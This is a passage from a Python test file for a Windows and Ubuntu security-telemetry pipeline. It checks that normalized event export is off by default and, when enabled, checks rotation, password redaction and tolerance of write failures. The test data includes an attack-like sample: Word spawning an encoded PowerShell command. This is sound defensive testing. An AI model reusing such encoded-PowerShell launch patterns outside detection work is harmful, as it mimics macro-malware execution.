            **os.environ,
            "EXECUTION_MODE": "TEST",
            "DATA_DIR": str(win_def_data),
        }
        win_def_env.pop("WINDOWS_NORMALIZED_EXPORT_ENABLED", None)
        win_def_env.pop("WINDOWS_NORMALIZED_EXPORT_DIR", None)
        win_def_script = f"""
import logging, os, sys
sys.path.insert(0, {json.dumps(str(repo_root / 'windows-telemetry'))})
from config.settings import config
from pipeline import WindowsDetectionPipeline
assert config.windows_normalized_export_enabled is False
assert config.normalized_export_dir == os.path.join(config.data_dir, 'research_normalized')
pipe = WindowsDetectionPipeline(logging.getLogger('win_def_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is False
"""
        p_wdef = subprocess.run([sys.executable, "-c", win_def_script], env=win_def_env, capture_output=True, text=True)
        assert p_wdef.returncode == 0, f"Windows default startup check failed: {p_wdef.stderr}"
        assert not (win_def_data / "research_normalized").exists()

        # 2. Windows enabled startup config, rotation, no raw secrets, and failure isolation
        win_en_data = tmp_path / "win_enabled_data"
        win_en_env = {
            **os.environ,
            "EXECUTION_MODE": "TEST",
            "DATA_DIR": str(win_en_data),
            "WINDOWS_NORMALIZED_EXPORT_ENABLED": "true",
            "WINDOWS_NORMALIZED_EXPORT_MAX_BYTES": "4096",
            "WINDOWS_NORMALIZED_EXPORT_MAX_FILES": "2",
            "WINDOWS_NORMALIZED_EXPORT_MAX_TOTAL_BYTES": "12288",
            "ENABLE_SYSTEM_COLLECTION": "false",
            "ENABLE_SYSMON_COLLECTION": "true",
            "WINDOWS_DETECTOR_VERSION": "1.1.0",
            "WINDOWS_ML_MODE": "disabled",
        }
        win_en_script = f"""
import builtins, logging, os, sys
sys.path.insert(0, {json.dumps(str(repo_root / 'windows-telemetry'))})
from pipeline import WindowsDetectionPipeline

pipe = WindowsDetectionPipeline(logging.getLogger('win_en_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is True
assert pipe.normalized_exporter.filename == 'normalized_events.jsonl'
assert os.path.basename(pipe.normalized_exporter.metadata_file) == 'normalized_capture_metadata.json'
pipe.sysmon_collector.is_initialized = False

ckpt_updates = []
for i in range(29):
    pipe._process_channel_batch(type('FakeCol', (), {{
        'log_name': 'Security',
        'current_epoch': 1,
        'collect_once': lambda self, raise_on_error=True, idx=i: [{{
            'timestamp': {_iso(t0)!r},
            'record_id': idx + 1,
            'event_id': 4624,
            'log_name': 'Security',
            'computer': 'PC2-WIN',
            'source_ip': '198.51.100.10',
            'target_user': 'employee1',
            'logon_type': 2,
            'command_line': f'powershell ' + {json.dumps(_synthetic_cli_pair('--password', ' ', 'win_rot'))} + f'_{{idx}} ' + ('Z' * 180),
            'raw_xml': '<Event>do_not_export_raw_xml</Event>',
            'channel_epoch': 1,
        }}],
        'update_checkpoint': lambda self, rid: ckpt_updates.append(rid),
    }})(), 'Security')

# Inject write failure on exporter during alert event; detection + checkpoint MUST still proceed
orig_open = builtins.open
norm_target = pipe.normalized_exporter.output_file
def _fail_norm_open(file, mode='r', *args, **kwargs):
    if str(file) == norm_target and 'a' in str(mode):
        raise OSError('simulated exporter disk full')
    return orig_open(file, mode, *args, **kwargs)

builtins.open = _fail_norm_open
try:
    pipe._process_channel_batch(type('FakeSysmonCol', (), {{
        'log_name': 'Sysmon',
        'current_epoch': 1,
        'collect_once': lambda self, raise_on_error=True: [{{
            'timestamp': {_iso(t0 + 50.0)!r},
            'record_id': 99,
            'event_id': 1,
            'log_name': 'Sysmon',
            'provider': 'Microsoft-Windows-Sysmon',
            'computer': 'PC2-WIN',
            'process_name': 'C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe',
            'parent_process_name': 'winword.exe',
            'command_line': {json.dumps("powershell.exe -EncodedCommand ZQBjAGgAbwA= " + _synthetic_cli_pair("--password", " ", "win_fail_99"))},
            'channel_epoch': 1,
        }}],
        'update_checkpoint': lambda self, rid: ckpt_updates.append(rid),
    }})(), 'Sysmon')
finally:
    builtins.open = orig_open

assert 99 in ckpt_updates
pipe.normalized_exporter.finalize_metadata()
"""
        proc_w = subprocess.run([sys.executable, "-c", win_en_script], env=win_en_env, capture_output=True, text=True)
        assert proc_w.returncode == 0, f"Windows config test failed: {proc_w.stderr}"
        win_effective_root = tmp_path / "win_enabled_data.tgam-mode-test"
        win_norm_dir = win_effective_root / "research_normalized"
        assert (win_norm_dir / "normalized_events.jsonl").is_file()
        assert (win_norm_dir / "normalized_events.jsonl.1").is_file()
        assert not (win_norm_dir / "normalized_events.jsonl.3").exists()
        assert (win_effective_root / "detections" / "detections.jsonl").is_file()
        win_meta = json.loads((win_norm_dir / "normalized_capture_metadata.json").read_text(encoding="utf-8"))
        assert win_meta["routine_non_alert_exported_total"] == 29
        assert win_meta["rotation_count"] >= 1
        assert win_meta["expired_files_removed_count"] >= 1
        assert win_meta["exporter_write_failures"] == 1
        total_disk = sum(p.stat().st_size for p in win_norm_dir.glob("normalized_events.jsonl*"))
        assert total_disk <= 12288
        all_win_text = "".join(p.read_text(encoding="utf-8") for p in win_norm_dir.glob("normalized_events.jsonl*"))
        assert "synthetic_win_rot_placeholder" not in all_win_text
        assert "--password=[REDACTED]" in all_win_text
        assert "do_not_export_raw_xml" not in all_win_text

        # 3. Ubuntu default-disabled & enabled startup config (stdlib-only, ml blocked)
        ubu_def_data = tmp_path / "ubu_default_data"
        ubu_def_env = {**os.environ, "EXECUTION_MODE": "TEST", "DATA_DIR": str(ubu_def_data)}
        ubu_def_env.pop("UBUNTU_NORMALIZED_EXPORT_ENABLED", None)
        ubu_def_script = f"""
import logging, os, sys
sys.modules['ml'] = None
sys.modules['ml.native_ml'] = None
sys.path.insert(0, {json.dumps(str(repo_root / 'ubuntu-telemetry'))})
from config.settings import config
from pipeline import UbuntuDetectionPipeline
assert config.ubuntu_normalized_export_enabled is False
pipe = UbuntuDetectionPipeline(logging.getLogger('ubu_def_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is False
"""
        p_udef = subprocess.run([sys.executable, "-c", ubu_def_script], env=ubu_def_env, capture_output=True, text=True)
        assert p_udef.returncode == 0, f"Ubuntu default startup check failed: {p_udef.stderr}"
        assert not (ubu_def_data / "research_normalized").exists()

        ubu_en_data = tmp_path / "ubu_enabled_data"
        ubu_en_env = {
            **os.environ,
            "EXECUTION_MODE": "TEST",
            "DATA_DIR": str(ubu_en_data),
            "UBUNTU_NORMALIZED_EXPORT_ENABLED": "true",
            "ENABLE_PROCESS_COLLECTION": "false",
        }
        ubu_en_script = f"""
import logging, os, sys
sys.modules['ml'] = None
sys.modules['ml.native_ml'] = None
sys.path.insert(0, {json.dumps(str(repo_root / 'ubuntu-telemetry'))})
from pipeline import UbuntuDetectionPipeline

pipe = UbuntuDetectionPipeline(logging.getLogger('ubu_en_test'), execution_mode='TEST')
assert pipe.normalized_exporter.enabled is True
assert pipe.normalized_exporter.filename == 'normalized_events.jsonl'
fake_col = type('FakeUbuCol', (), {{
    'channel': 'auth.log',
    'current_epoch': 1,
    'update_checkpoint': lambda self, rid, off: None,
}})()
pipe._process_channel_records([
    {{
        'hostname': 'pc3-ubuntu',
        'timestamp': {_iso(t0)!r},
        'record_id': 1,
        'byte_offset': 64,
        'event_subtype': 'ssh_login_success',
        'auth_status': 'accepted',
        'source_ip': '198.51.100.20',
        'username': 'ubuntu',
        'process': 'sshd',
    }}
], fake_col, pipe.normalizer.normalize)
proc_col = type('FakeProcCol', (), {{
    'channel': 'proc_snapshot',
    'current_epoch': 1,
    'update_checkpoint': lambda self, rid, off: None,
}})()
pipe._process_channel_records([
    {{
        'hostname': 'pc3-ubuntu',
        'timestamp': {_iso(t0 + 5.0)!r},
        'record_id': 2,
        'byte_offset': 128,
        'name': 'ssh',
        'cmdline': {json.dumps("ssh " + _synthetic_cli_pair("--password", " ", "ubu_cfg_01"))},
        'username': 'ubuntu',
    }}
], proc_col, pipe.normalizer.normalize_process_event)
pipe.normalized_exporter.finalize_metadata()
"""
        proc_u = subprocess.run([sys.executable, "-c", ubu_en_script], env=ubu_en_env, capture_output=True, text=True)
        assert proc_u.returncode == 0, f"Ubuntu config test failed: {proc_u.stderr}"
        ubu_norm_dir = tmp_path / "ubu_enabled_data.tgam-mode-test" / "research_normalized"
        assert (ubu_norm_dir / "normalized_events.jsonl").is_file()
        assert (ubu_norm_dir / "normalized_capture_metadata.json").is_file()
        ubu_raw = (ubu_norm_dir / "normalized_events.jsonl").read_text(encoding="utf-8")
        assert "synthetic_ubu_cfg_01_placeholder" not in ubu_raw
        assert "--password=[REDACTED]" in ubu_raw
        ubu_meta = json.loads((ubu_norm_dir / "normalized_capture_metadata.json").read_text(encoding="utf-8"))
        assert ubu_meta["routine_non_alert_exported_total"] == 2
        assert any(g["channel"] == "proc_process" and g["gap_kind"] == "collector_disabled" for g in ubu_meta["collector_visibility_gaps"])

        # PC1 imports PC3 Ubuntu export read-only cleanly
        pc3_man = run_physical_capture_workflow(
            os_name="ubuntu",
            events_jsonl_path=ubu_norm_dir / "normalized_events.jsonl",
        )
        assert pc3_man["capture_completeness"]["interval_completeness_status"] == "COMPLETE"
        assert pc3_man["input_provenance"]["source_dataset_kind"] == "complete_normalized_export"
